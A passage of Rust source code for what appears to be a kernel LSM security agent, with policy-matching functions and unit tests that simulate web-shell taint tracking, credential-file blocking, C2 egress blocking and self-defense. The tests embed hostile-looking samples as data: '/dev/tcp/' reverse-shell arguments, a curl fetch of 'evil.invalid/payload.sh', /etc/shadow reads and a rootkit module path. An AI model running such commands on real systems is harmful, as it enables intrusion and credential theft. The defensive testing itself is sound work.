            return false;
        }
        if c.net_set_op == abi::SET_OP_NOT_IN && in_set {
            return false;
        }
    }

    true
}

fn match_args_host(
    op: u8,
    pat: &[u8; ARGS_PATTERN_LEN],
    raw_plen: u8,
    hay: &[u8; ARGS_WINDOW_LEN],
    raw_hlen: u32,
) -> bool {
    if op == abi::STR_OP_NONE {
        return true;
    }
    let plen = (raw_plen as usize).min(ARGS_PATTERN_LEN);
    let hlen = (raw_hlen as usize).min(ARGS_WINDOW_LEN);
    let hay_slice = &hay[..hlen];
    let pat_slice = &pat[..plen];
    match op {
        abi::STR_OP_EXACT => hay_slice == pat_slice,
        abi::STR_OP_NOT_EXACT => hay_slice != pat_slice,
        abi::STR_OP_PREFIX => hlen >= plen && &hay_slice[..plen] == pat_slice,
        abi::STR_OP_NOT_PREFIX => !(hlen >= plen && &hay_slice[..plen] == pat_slice),
        abi::STR_OP_POSTFIX => hlen >= plen && &hay_slice[hlen - plen..hlen] == pat_slice,
        abi::STR_OP_NOT_POSTFIX => !(hlen >= plen && &hay_slice[hlen - plen..hlen] == pat_slice),
        abi::STR_OP_CONTAINS => {
            plen > 0 && hlen >= plen && hay_slice.windows(plen).any(|w| w == pat_slice)
        }
        abi::STR_OP_NOT_CONTAINS => {
            !(plen > 0 && hlen >= plen && hay_slice.windows(plen).any(|w| w == pat_slice))
        }
        _ => true,
    }
}

fn write_args_window(dst: &mut [u8; ARGS_WINDOW_LEN], s: &str) -> usize {
    dst.fill(0);
    let bytes = s.as_bytes();
    let len = bytes.len().min(ARGS_WINDOW_LEN);
    dst[..len].copy_from_slice(&bytes[..len]);
    len
}

/// 将双栈 IPv4-mapped IPv6（`::ffff:a.b.c.d`）解包归一化为标准 IPv4，
/// 与内核 `socket_connect` / `socket_sendmsg` / `socket_bind` 挂点保持 1:1 语义一致。
pub fn canonicalize_ip(ip: IpAddr) -> IpAddr {
    match ip {
        IpAddr::V4(v4) => IpAddr::V4(v4),
        IpAddr::V6(v6) => match v6.to_ipv4_mapped() {
            Some(v4) => IpAddr::V4(v4),
            None => IpAddr::V6(v6),
        },
    }
}

fn match_string_host(
    op: u8,
    pat: &[u8; PATH_PATTERN_LEN],
    plen: u8,
    hay: &[u8; PATH_PATTERN_LEN],
    hlen: u32,
) -> bool {
    match op {
        abi::STR_OP_NONE => true,
        abi::STR_OP_NOT_EXACT => !match_str_raw_host(abi::STR_OP_EXACT, pat, plen, hay, hlen),
        abi::STR_OP_NOT_PREFIX => !match_str_raw_host(abi::STR_OP_PREFIX, pat, plen, hay, hlen),
        abi::STR_OP_NOT_POSTFIX => !match_str_raw_host(abi::STR_OP_POSTFIX, pat, plen, hay, hlen),
        other => match_str_raw_host(other, pat, plen, hay, hlen),
    }
}

fn match_str_raw_host(
    op: u8,
    pat: &[u8; PATH_PATTERN_LEN],
    raw_plen: u8,
    hay: &[u8; PATH_PATTERN_LEN],
    raw_hlen: u32,
) -> bool {
    let plen = (raw_plen as usize).min(PATH_PATTERN_LEN - 1);
    let hlen = (raw_hlen as usize).min(PATH_PATTERN_LEN - 1);
    match op {
        abi::STR_OP_EXACT => hlen == plen && hay[..plen] == pat[..plen],
        abi::STR_OP_PREFIX => hlen >= plen && hay[..plen] == pat[..plen],
        abi::STR_OP_POSTFIX => {
            let plen = plen.min(POSTFIX_MAX_LEN);
            if hlen < plen {
                return false;
            }
            let start = hlen - plen;
            hay[start..start + plen] == pat[..plen]
        }
        _ => true,
    }
}

fn match_cidr_128_host(ip: &[u8; 16], net_addr: &[u8; 16], net_mask: &[u8; 16]) -> bool {
    for i in 0..16 {
        if (ip[i] & net_mask[i]) != (net_addr[i] & net_mask[i]) {
            return false;
        }
    }
    true
}

fn write_c_buf(dst: &mut [u8], s: &str) -> usize {
    dst.fill(0);
    if dst.is_empty() {
        return 0;
    }
    let max = dst.len() - 1;
    let bytes = s.as_bytes();
    let len = bytes.len().min(max);
    dst[..len].copy_from_slice(&bytes[..len]);
    len
}

fn encode_ip(ip: Option<IpAddr>) -> (u8, [u8; 16]) {
    let mut buf = [0u8; 16];
    match ip {
        None => (0, buf),
        Some(IpAddr::V4(v4)) => {
            buf[..4].copy_from_slice(&v4.octets());
            (abi::AF_INET_VAL, buf)
        }
        Some(IpAddr::V6(v6)) => {
            buf.copy_from_slice(&v6.octets());
            (abi::AF_INET6_VAL, buf)
        }
    }
}

pub fn decode_remote_ip(family: u8, addr: &[u8; 16]) -> Option<IpAddr> {
    match family {
        abi::AF_INET_VAL => Some(IpAddr::V4(Ipv4Addr::new(
            addr[0], addr[1], addr[2], addr[3],
        ))),
        abi::AF_INET6_VAL => Some(IpAddr::V6(Ipv6Addr::from(*addr))),
        _ => None,
    }
}

pub fn action_label(action_taken: u16) -> &'static str {
    if (action_taken & abi::ACT_WOULD_BLOCK) != 0 {
        "would_block"
    } else if (action_taken & abi::ACT_SIGKILL) != 0 {
        "sigkill"
    } else if (action_taken & abi::ACT_OVERRIDE) != 0 {
        "override"
    } else {
        "audit"
    }
}

/// 将内核 `LsmAuditEvent` 封装为统一高优（`Priority::Critical`）`AgentEvent`。
pub fn audit_to_agent_event(
    agent_id: &str,
    ev: &LsmAuditEvent,
    mode: ProtectionMode,
    rule_ioas: &BTreeMap<String, String>,
) -> AgentEvent {
    let rule_id = abi::c_bytes_to_str(&ev.rule_id);
    let comm = abi::c_bytes_to_str(&ev.comm);
    let binary_path = abi::c_bytes_to_str(&ev.binary_path);
    let target_path = abi::c_bytes_to_str(&ev.target_path);
    let hook = abi::hook_name(ev.hook_id);
    let enforcement_action = action_label(ev.action_taken);
    let would_block = (ev.action_taken & abi::ACT_WOULD_BLOCK) != 0;
    let blocked = !would_block && (ev.action_taken & (abi::ACT_OVERRIDE | abi::ACT_SIGKILL)) != 0;
    let sigkilled = !would_block && (ev.action_taken & abi::ACT_SIGKILL) != 0;
    let ioa_id = rule_ioas.get(&rule_id).cloned();

    let (class_uid, activity_id) = match ev.hook_id {
        abi::HOOK_PROCESS_EXEC
        | abi::HOOK_PTRACE
        | abi::HOOK_MEMORY_EXEC
        | abi::HOOK_CRED_ESCALATE => (1007, 99),
        abi::HOOK_FILE_OPEN | abi::HOOK_FILE_UNLINK | abi::HOOK_FILE_RENAME => (1001, 99),
        abi::HOOK_SOCKET_CONNECT | abi::HOOK_SOCKET_BIND | abi::HOOK_SOCKET_SENDMSG => (4001, 99),
        abi::HOOK_KERNEL_MODULE => (1005, 1),
        abi::HOOK_SELF_DEFENSE => (1001, 99),
        _ => (1007, 99),
    };

    let remote_ip = decode_remote_ip(ev.remote_family, &ev.remote_addr);
    let conn_tuple = match remote_ip {
        Some(ip) if ev.remote_port > 0 => format!("{ip}:{}", ev.remote_port),
        Some(ip) => ip.to_string(),
        None => String::new(),
    };

    let mut raw = serde_json::json!({
        "activity_id": activity_id,
        "lsm": {
            "hook": hook,
            "rule_id": rule_id,
            "ioa_id": ioa_id,
            "policy_version": ev.policy_version,
            "protection_mode": mode.as_str(),
            "action": enforcement_action,
            "blocked": blocked,
            "would_block": would_block,
            "sigkilled": sigkilled,
            "errno": ev.errno_ret,
            "access_ops": ev.access_ops,
            "in_container": ev.in_container != 0,
        },
        "process": {
            "pid": ev.pid,
            "name": comm,
            "uid_num": ev.uid,
            "file": { "path": binary_path },
            "parent_process": { "pid": ev.ppid },
        },
    });
    if !target_path.is_empty() {
        raw["file"] = serde_json::json!({ "path": target_path });
    }
    if let Some(ip) = remote_ip {
        raw["dst_endpoint"] = serde_json::json!({
            "ip": ip.to_string(),
            "port": ev.remote_port,
        });
    }

    let mut attributes = std::collections::HashMap::new();
    attributes.insert("lsm_hook".into(), hook.to_string());
    attributes.insert("rule_id".into(), rule_id);
    if let Some(ioa) = ioa_id {
        attributes.insert("ioa_id".into(), ioa);
    }
    attributes.insert("enforcement_action".into(), enforcement_action.to_string());
    attributes.insert("protection_mode".into(), mode.as_str().to_string());
    attributes.insert("policy_version".into(), ev.policy_version.to_string());

    let effective_target = if !target_path.is_empty() {
        target_path
    } else if !binary_path.is_empty() {
        binary_path
    } else {
        conn_tuple.clone()
    };

    AgentEvent {
        agent_id: agent_id.to_string(),
        ts_unix_ns: SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap_or_default()
            .as_nanos() as i64,
        class_uid,
        process_guid: String::new(),
        parent_process_guid: String::new(),
        username: ev.uid.to_string(),
        conn_tuple,
        raw_json: raw.to_string(),
        dropped_events: 0,
        priority: EventPriority::Critical as i32,
        activity_id,
        target_path: effective_target,
        attributes,
        ..Default::default()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::compiler::compile;
    use crate::model::{
        ActionKind, ArgsPredicate, BinaryPredicate, FileOp, HookPoint, LsmPolicy, NetProto,
        NetworkPredicate, PathPredicate, PolicyRule, PortRange, ProcessPredicate, RuleAction,
        RuleSelector, SelfDefenseConfig, SetPredicate, StateMatchOp, StateMutation, StatePredicate,
        StringOp,
    };

    fn multi_stage_policy(mode: ProtectionMode, version: u64) -> LsmPolicy {
        LsmPolicy {
            version,
            mode,
            self_defense: SelfDefenseConfig::default(),
            rules: vec![
                // 阶段 1：容器内 nginx 派生 Shell 时打上染色状态 state=1，并开启 followChildren 向孙进程传播
                PolicyRule {
                    id: "taint-web-shell".into(),
                    ioa_id: Some("IOA-WEB-TAINT".into()),
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_parent_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/usr/sbin/nginx".into()],
                            follow_children: false,
                        }),
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/bin/sh".into(), "/bin/bash".into()],
                            follow_children: true,
                        }),
                        match_process: Some(ProcessPredicate {
                            in_container: Some(true),
                            ..Default::default()
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Post,
                        errno: None,
                        update_state: Some(StateMutation::Set(1)),
                    },
                },
                // 阶段 2A：被染色进程树（state==1）读取敏感凭据文件时同步阻断并强杀
                PolicyRule {
                    id: "block-tainted-cred-read".into(),
                    ioa_id: Some("IOA-CRED-001".into()),
                    hook: HookPoint::FileOpen,
                    selectors: vec![RuleSelector {
                        match_paths: Some(PathPredicate {
                            operator: StringOp::In,
                            values: vec!["/etc/shadow".into(), "/run/secrets/token".into()],
                            operations: vec![FileOp::Read],
                        }),
                        match_process: Some(ProcessPredicate {
                            match_state: Some(StatePredicate {
                                operator: StateMatchOp::Equal,
                                value: 1,
                            }),
                            ..Default::default()
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Sigkill,
                        errno: Some(-13),
                        update_state: None,
                    },
                },
                // 阶段 2B：被染色进程树（state==1）外连非 10.0.0.0/8 公网或云元数据时同步阻断并强杀
                PolicyRule {
                    id: "block-tainted-egress".into(),
                    ioa_id: Some("IOA-C2-EGRESS".into()),
                    hook: HookPoint::SocketConnect,
                    selectors: vec![RuleSelector {
                        match_network: Some(NetworkPredicate {
                            cidrs: vec!["10.0.0.0/8".into()],
                            negate_cidrs: true,
                            ports: vec![PortRange { min: 1, max: 65535 }],
                            protocol: Some(NetProto::Tcp),
                        }),
                        match_process: Some(ProcessPredicate {
                            match_state: Some(StatePredicate {
                                operator: StateMatchOp::Equal,
                                value: 1,
                            }),
                            ..Default::default()
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Sigkill,
                        errno: Some(-1),
                        update_state: None,
                    },
                },
            ],
            ..Default::default()
        }
    }

    #[test]
    fn stateful_multi_stage_ioa_propagates_across_children_and_enforces() {
        let mut sim = PolicySimulator::new(9999);
        let compiled = compile(&multi_stage_policy(ProtectionMode::Enforcing, 10)).unwrap();
        sim.swap_policy(&compiled);

        // 1. 容器内 nginx 启动并正常外连公网 API -> 未被染色，完全放行
        let r_nginx = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 100,
            ppid: 1,
            binary_path: "/usr/sbin/nginx".into(),
            in_container: true,
            access_ops: abi::ACC_EXEC,
            ..Default::default()
        });
        assert_eq!(r_nginx.ret_errno, 0);
        assert!(r_nginx.audit_event.is_none());

        let r_nginx_net = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_SOCKET_CONNECT,
            pid: 100,
            ppid: 1,
            in_container: true,
            remote_ip: Some("198.51.100.42".parse().unwrap()),
            remote_port: 443,
            remote_proto: abi::IPPROTO_TCP_VAL,
            ..Default::default()
        });
        assert_eq!(r_nginx_net.ret_errno, 0);

        // 2. nginx 遭利用派生 /bin/sh (pid=200) -> 命中阶段 1，Post 审计 + 设置 state=1 + followChildren
        let r_sh = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 200,
            ppid: 100,
            comm: "sh".into(),
            binary_path: "/bin/sh".into(),
            in_container: true,
            access_ops: abi::ACC_EXEC,
            ..Default::default()
        });
        assert_eq!(r_sh.ret_errno, 0);
        assert_eq!(
            abi::c_bytes_to_str(&r_sh.audit_event.unwrap().rule_id),
            "taint-web-shell"
        );

        // 3. /bin/sh 再派生孙进程 /usr/bin/curl (pid=201) -> 自动继承 state=1
        let r_curl = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 201,
            ppid: 200,
            comm: "curl".into(),
            binary_path: "/usr/bin/curl".into(),
            in_container: true,
            access_ops: abi::ACC_EXEC,
            ..Default::default()
        });
        assert_eq!(r_curl.ret_errno, 0);

        // 4. 孙进程 curl 连内网 10.20.1.5:8080 -> 在白名单网段内，放行
        let r_lan = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_SOCKET_CONNECT,
            pid: 201,
            ppid: 200,
            comm: "curl".into(),
            in_container: true,
            remote_ip: Some("10.20.1.5".parse().unwrap()),
            remote_port: 8080,
            remote_proto: abi::IPPROTO_TCP_VAL,
            ..Default::default()
        });
        assert_eq!(r_lan.ret_errno, 0);

        // 5. 孙进程 curl 连公网 C2 203.0.113.77:4444 -> 命中阶段 2B，同步返回 -EPERM + SIGKILL！
        let r_c2 = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_SOCKET_CONNECT,
            pid: 201,
            ppid: 200,
            comm: "curl".into(),
            in_container: true,
            remote_ip: Some("203.0.113.77".parse().unwrap()),
            remote_port: 4444,
            remote_proto: abi::IPPROTO_TCP_VAL,
            ..Default::default()
        });
        assert_eq!(r_c2.ret_errno, -1);
        assert!(r_c2.sigkilled);
        let ev = r_c2.audit_event.expect("阻断必须生成审计事件");
        let agent_ev =
            audit_to_agent_event("agent-lsm", &ev, ProtectionMode::Enforcing, sim.rule_ioas());
        assert_eq!(agent_ev.priority, EventPriority::Critical as i32);
        assert_eq!(
            agent_ev.attributes.get("rule_id").unwrap(),
            "block-tainted-egress"
        );
        assert_eq!(agent_ev.attributes.get("ioa_id").unwrap(), "IOA-C2-EGRESS");
        assert_eq!(
            agent_ev.attributes.get("enforcement_action").unwrap(),
            "sigkill"
        );
        assert_eq!(agent_ev.conn_tuple, "203.0.113.77:4444");

        // 6. 被染色的 /bin/sh 尝试读取 /etc/shadow -> 命中阶段 2A，返回 -EACCES (-13) + SIGKILL
        let r_cred = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_OPEN,
            pid: 200,
            ppid: 100,
            comm: "sh".into(),
            target_path: "/etc/shadow".into(),
            access_ops: abi::ACC_READ,
            in_container: true,
            ..Default::default()
        });
        assert_eq!(r_cred.ret_errno, -13);
        assert!(r_cred.sigkilled);
    }

    #[test]
    fn three_tier_modes_and_dual_bank_hot_swap_preserve_state() {
        let mut sim = PolicySimulator::new(9999);

        // Bank B (version 1): ObserveOnly 模式先建立染色并观察拟阻断
        let p_obs = compile(&multi_stage_policy(ProtectionMode::ObserveOnly, 1)).unwrap();
        sim.swap_policy(&p_obs);
        assert_eq!(sim.cfg.active_bank, 1);

        sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 100,
            ppid: 1,
            binary_path: "/usr/sbin/nginx".into(),
            in_container: true,
            ..Default::default()
        });
        sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 200,
            ppid: 100,
            binary_path: "/bin/sh".into(),
            in_container: true,
            ..Default::default()
        });

        let obs_read = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_OPEN,
            pid: 200,
            ppid: 100,
            target_path: "/etc/shadow".into(),
            access_ops: abi::ACC_READ,
            in_container: true,
            ..Default::default()
        });
        assert_eq!(obs_read.ret_errno, 0, "ObserveOnly 模式不得阻断业务调用");
        assert!(!obs_read.sigkilled);
        let obs_ev = obs_read.audit_event.unwrap();
        assert_ne!(obs_ev.action_taken & abi::ACT_WOULD_BLOCK, 0);
        assert_eq!(action_label(obs_ev.action_taken), "would_block");

        // 双槽原子翻转至 Bank A (version 2): Compatible 模式，既有 pid=200 染色不丢失，拦截调用但不发 SIGKILL
        let p_compat = compile(&multi_stage_policy(ProtectionMode::Compatible, 2)).unwrap();
        sim.swap_policy(&p_compat);
        assert_eq!(sim.cfg.active_bank, 0);

        let compat_read = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_OPEN,
            pid: 200,
            ppid: 100,
            target_path: "/etc/shadow".into(),
            access_ops: abi::ACC_READ,
            in_container: true,
            ..Default::default()
        });
        assert_eq!(compat_read.ret_errno, -13);
        assert!(
            !compat_read.sigkilled,
            "Compatible 模式应抑制内核态 SIGKILL"
        );
    }

    #[test]
    fn kernel_self_defense_blocks_tampering_and_exempts_agent_and_pid1() {
        let agent_pid = 4242;
        let mut sim = PolicySimulator::new(agent_pid);
        let key_inode = ProtectedInode {
            dev: 2049,
            ino: 8888,
        };
        sim.protect_inode(key_inode);

        let compiled = compile(&multi_stage_policy(ProtectionMode::Enforcing, 5)).unwrap();
        sim.swap_policy(&compiled);

        // 1. 攻击者进程 (pid=6666) 试图 kill -9 xdr-agent -> 内核返回 -EPERM 并告警
        let kill_attempt = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_SELF_DEFENSE,
            pid: 6666,
            target_pid: Some(agent_pid),
            signal: 9,
            comm: "attacker".into(),
            ..Default::default()
        });
        assert_eq!(kill_attempt.ret_errno, -1);
        assert_eq!(
            abi::c_bytes_to_str(&kill_attempt.audit_event.unwrap().rule_id),
            "__self_defense_kill__"
        );

        // 2. systemd (PID 1) 向 xdr-agent 发送 SIGTERM 执行正常停机升级 -> 放行
        let pid1_stop = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_SELF_DEFENSE,
            pid: 1,
            target_pid: Some(agent_pid),
            signal: 15,
            comm: "systemd".into(),
            ..Default::default()
        });
        assert_eq!(pid1_stop.ret_errno, 0);

        // 3. 攻击者进程尝试 ptrace 附加 xdr-agent -> 拦截
        let ptrace_attempt = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PTRACE,
            pid: 6666,
            target_pid: Some(agent_pid),
            ..Default::default()
        });
        assert_eq!(ptrace_attempt.ret_errno, -1);

        // 4. 攻击者尝试删除或覆盖 Agent 私钥/策略文件 Inode -> 拦截；Agent 自身原子持久化更新 -> 放行
        let unlink_attempt = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_UNLINK,
            pid: 6666,
            target_path: "lsm-policy.json".into(),
            target_inode: Some(key_inode),
            ..Default::default()
        });
        assert_eq!(unlink_attempt.ret_errno, -1);

        let agent_self_write = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_FILE_OPEN,
            pid: agent_pid,
            target_path: "/etc/xdr/lsm-policy.json".into(),
            access_ops: abi::ACC_WRITE,
            target_inode: Some(key_inode),
            ..Default::default()
        });
        assert_eq!(agent_self_write.ret_errno, 0);
    }

    #[test]
    fn postfix_not_prefix_or_selectors_and_state_delete_work_end_to_end() {
        use crate::model::UidRange;

        let policy = LsmPolicy {
            version: 15,
            mode: ProtectionMode::Enforcing,
            self_defense: SelfDefenseConfig::default(),
            rules: vec![
                PolicyRule {
                    id: "block-rogue-kmod".into(),
                    ioa_id: Some("IOA-ROOTKIT-KMOD".into()),
                    hook: HookPoint::KernelModuleLoad,
                    selectors: vec![RuleSelector {
                        match_paths: Some(PathPredicate {
                            operator: StringOp::NotPrefix,
                            values: vec!["/lib/modules/".into()],
                            operations: Vec::new(),
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Override,
                        errno: Some(-1),
                        update_state: None,
                    },
                },
                PolicyRule {
                    id: "protect-ssh-keys".into(),
                    ioa_id: None,
                    hook: HookPoint::FileOpen,
                    selectors: vec![
                        RuleSelector {
                            match_paths: Some(PathPredicate {
                                operator: StringOp::Postfix,
                                values: vec!["/.ssh/authorized_keys".into()],
                                operations: vec![FileOp::Write, FileOp::Append],
                            }),
                            match_process: Some(ProcessPredicate {
                                in_container: Some(true),
                                ..Default::default()
                            }),
                            ..Default::default()
                        },
                        RuleSelector {
                            match_paths: Some(PathPredicate {
                                operator: StringOp::Postfix,
                                values: vec!["/.ssh/authorized_keys".into()],
                                operations: vec![FileOp::Write, FileOp::Append],
                            }),
                            match_process: Some(ProcessPredicate {
                                uid_range: Some(UidRange {
                                    min: 1000,
                                    max: 65535,
                                }),
                                ..Default::default()
                            }),
                            ..Default::default()
                        },
                    ],
                    action: RuleAction {
                        kind: ActionKind::Override,
                        errno: Some(-13),
                        update_state: None,
                    },
                },
                PolicyRule {
                    id: "set-stage".into(),
                    ioa_id: None,
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/opt/app/worker".into()],
                            follow_children: true,
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Post,
                        errno: None,
                        update_state: Some(StateMutation::Set(7)),
                    },
                },
                PolicyRule {
                    id: "clear-stage".into(),
                    ioa_id: None,
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/opt/app/sanitizer".into()],
                            follow_children: false,
                        }),
                        match_process: Some(ProcessPredicate {
                            match_state: Some(StatePredicate {
                                operator: StateMatchOp::Equal,
                                value: 7,
                            }),
                            ..Default::default()
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Post,
                        errno: None,
                        update_state: Some(StateMutation::Delete),
                    },
                },
                PolicyRule {
                    id: "deny-if-still-tainted".into(),
                    ioa_id: None,
                    hook: HookPoint::FileOpen,
                    selectors: vec![RuleSelector {
                        match_paths: Some(PathPredicate {
                            operator: StringOp::In,
                            values: vec!["/etc/app/secret.key".into()],
                            operations: vec![FileOp::Read],
                        }),
                        match_process: Some(ProcessPredicate {
                            match_state: Some(StatePredicate {
                                operator: StateMatchOp::Equal,
                                value: 7,
                            }),
                            ..Default::default()
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Override,
                        errno: Some(-1),
                        update_state: None,
                    },
                },
            ],
            ..Default::default()
        };

        let mut sim = PolicySimulator::new(9999);
        sim.swap_policy(&compile(&policy).unwrap());

        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_KERNEL_MODULE,
                pid: 300,
                target_path: "/lib/modules/6.8.0/kernel/drivers/net/tun.ko".into(),
                ..Default::default()
            })
            .ret_errno,
            0
        );
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_KERNEL_MODULE,
                pid: 300,
                target_path: "/tmp/diamorphine.ko".into(),
                ..Default::default()
            })
            .ret_errno,
            -1
        );

        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 301,
                uid: 1001,
                in_container: false,
                target_path: "/home/alice/.ssh/authorized_keys".into(),
                access_ops: abi::ACC_WRITE | abi::ACC_APPEND,
                ..Default::default()
            })
            .ret_errno,
            -13
        );
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 302,
                uid: 0,
                in_container: false,
                target_path: "/root/.ssh/authorized_keys".into(),
                access_ops: abi::ACC_READ,
                ..Default::default()
            })
            .ret_errno,
            0
        );

        sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 500,
            binary_path: "/opt/app/worker".into(),
            ..Default::default()
        });
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 500,
                target_path: "/etc/app/secret.key".into(),
                access_ops: abi::ACC_READ,
                ..Default::default()
            })
            .ret_errno,
            -1
        );
        sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 500,
            binary_path: "/opt/app/sanitizer".into(),
            ..Default::default()
        });
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 500,
                target_path: "/etc/app/secret.key".into(),
                access_ops: abi::ACC_READ,
                ..Default::default()
            })
            .ret_errno,
            0
        );
    }

    #[test]
    fn match_args_operators_strict_zero_toctou_and_256b_window_boundary() {
        let policy = LsmPolicy {
            version: 21,
            mode: ProtectionMode::Enforcing,
            rules: vec![
                PolicyRule {
                    id: "block-dev-tcp-contains".into(),
                    ioa_id: Some("IOA-EXEC-ARGS".into()),
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/bin/bash".into()],
                            follow_children: false,
                        }),
                        match_args: Some(ArgsPredicate {
                            operator: StringOp::Contains,
                            values: vec!["/dev/tcp/".into()],
                            strict_zero_toctou: true,
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Sigkill,
                        errno: Some(-1),
                        update_state: None,
                    },
                },
                PolicyRule {
                    id: "block-curl-not-https".into(),
                    ioa_id: None,
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/usr/bin/curl".into()],
                            follow_children: false,
                        }),
                        match_args: Some(ArgsPredicate {
                            operator: StringOp::NotContains,
                            values: vec!["https://".into()],
                            strict_zero_toctou: false,
                        }),
                        match_process: Some(ProcessPredicate {
                            in_container: Some(true),
                            ..Default::default()
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Override,
                        errno: Some(-13),
                        update_state: None,
                    },
                },
                PolicyRule {
                    id: "audit-python-c-prefix".into(),
                    ioa_id: None,
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/usr/bin/python3".into()],
                            follow_children: false,
                        }),
                        match_args: Some(ArgsPredicate {
                            operator: StringOp::Prefix,
                            values: vec!["-c ".into()],
                            strict_zero_toctou: false,
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Post,
                        errno: None,
                        update_state: None,
                    },
                },
                PolicyRule {
                    id: "block-exact-arg".into(),
                    ioa_id: None,
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/usr/bin/id".into()],
                            follow_children: false,
                        }),
                        match_args: Some(ArgsPredicate {
                            operator: StringOp::In,
                            values: vec!["--root-probe".into()],
                            strict_zero_toctou: false,
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Override,
                        errno: Some(-1),
                        update_state: None,
                    },
                },
            ],
            ..Default::default()
        };

        let compiled = compile(&policy).unwrap();
        assert_ne!(
            compiled.clauses[0].action_flags & abi::ACT_STRICT_ZERO_TOCTOU,
            0
        );
        let mut sim = PolicySimulator::new(9999);
        sim.swap_policy(&compiled);

        // 1. Contains 命中（256B 窗口内末尾恰好容纳 "/dev/tcp/"）
        let pad_inside = "x".repeat(ARGS_WINDOW_LEN - "/dev/tcp/".len());
        let inside_res = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 700,
            binary_path: "/bin/bash".into(),
            args: format!("{pad_inside}/dev/tcp/"),
            ..Default::default()
        });
        assert_eq!(inside_res.ret_errno, -1);
        assert!(inside_res.sigkilled);

        // 2. 超出 256B 窗口边界（跨越或完全位于 256B 之后）不命中
        let pad_span = "x".repeat(ARGS_WINDOW_LEN - 4);
        let span_res = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 701,
            binary_path: "/bin/bash".into(),
            args: format!("{pad_span}/dev/tcp/10.0.0.1/4444"),
            ..Default::default()
        });
        assert_eq!(span_res.ret_errno, 0);

        let pad_beyond = "x".repeat(ARGS_WINDOW_LEN);
        let beyond_res = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 702,
            binary_path: "/bin/bash".into(),
            args: format!("{pad_beyond}/dev/tcp/10.0.0.1/4444"),
            ..Default::default()
        });
        assert_eq!(beyond_res.ret_errno, 0);

        // 3. NotContains：不含 https:// 被拒绝，含 https:// 放行
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_PROCESS_EXEC,
                pid: 703,
                binary_path: "/usr/bin/curl".into(),
                args: "http://evil.invalid/payload.sh".into(),
                in_container: true,
                ..Default::default()
            })
            .ret_errno,
            -13
        );
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_PROCESS_EXEC,
                pid: 704,
                binary_path: "/usr/bin/curl".into(),
                args: "https://internal.example/health".into(),
                in_container: true,
                ..Default::default()
            })
            .ret_errno,
            0
        );

        // 4. Prefix & In 精确匹配
